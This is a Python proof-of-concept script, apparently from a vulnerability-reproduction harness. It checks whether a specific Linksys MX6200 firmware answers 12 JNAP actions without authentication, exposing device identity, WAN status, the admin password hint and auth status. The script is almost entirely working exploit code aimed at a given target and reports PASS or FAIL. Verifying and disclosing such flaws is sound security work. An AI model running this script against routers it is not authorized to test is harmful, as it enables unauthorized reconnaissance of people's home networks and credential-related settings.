#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-jnap-unauth-info - unauthenticated JNAP information/state disclosure on
Linksys MX6200 1.0.14.216738 (same class as CVE-2026-127273 on EA8100).

A set of JNAP actions registered without an auth flag answer _ErrorUnauthorized
if credentials are missing - but 12 of them return OK to an unauthenticated
request, exposing device identity, WAN status, admin-password auth status and
more.  Control: an auth-required action returns _ErrorUnauthorized.
"""
import argparse
import sys

from _common import Checks, finish, jnap, nonce, parse_target

UNAUTH_ACTIONS = [
    "core/GetAdminPasswordAuthStatus",
    "core/GetAdminPasswordHint",
    "core/GetDeviceInfo",
    "core/GetUnsecuredWiFiWarning",
    "nodes/setup/GetAutoConfigurationSettings",
    "nodes/setup/IsAdminPasswordSetByUser",
    "nodes/smartmode/GetDeviceMode",
    "ownednetwork/IsOwnedNetwork",
    "router/GetWANExternal",
    "router/GetWANStatus",
    "router/GetWANStatus3",
    "ui/GetRemoteSetting",
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    print(f"target={args.target} host={host} http={port} nonce={nonce()}")

    checks = Checks()

    st, j, _ = jnap(host, port, "nodes/setup/GetSimpleWiFiSettings", {}, creds=None)
    checks.add("control: auth-required GetSimpleWiFiSettings without credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    ok_actions = []
    samples = {}
    for action in UNAUTH_ACTIONS:
        st, j, txt = jnap(host, port, action, {}, creds=None, timeout=20)
        res = (j or {}).get("result")
        print(f"  {action}: result={res} body={txt[:110]!r}")
        if res == "OK":
            ok_actions.append(action)
            samples[action] = txt[:120].replace("\n", " ")

    checks.add("12 unauthenticated JNAP actions answered OK (state/config disclosure)",
               len(ok_actions) == len(UNAUTH_ACTIONS),
               f"{len(ok_actions)}/{len(UNAUTH_ACTIONS)} ok; sample: {samples.get('router/GetWANStatus', '')[:80]}")

    checks.add("disclosed device identity (GetDeviceInfo OK)",
               "core/GetDeviceInfo" in ok_actions,
               samples.get("core/GetDeviceInfo", ""))

    checks.add("disclosed admin password auth status (GetAdminPasswordAuthStatus OK)",
               "core/GetAdminPasswordAuthStatus" in ok_actions,
               samples.get("core/GetAdminPasswordAuthStatus", ""))

    if checks.all_ok:
        finish("PASS",
               f"{len(ok_actions)}/{len(UNAUTH_ACTIONS)} unauthenticated JNAP actions returned OK "
               f"(GetDeviceInfo/GetWANStatus/GetWANStatus3/GetAdminPasswordAuthStatus etc.); "
               f"auth-required GetSimpleWiFiSettings -> _ErrorUnauthorized")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
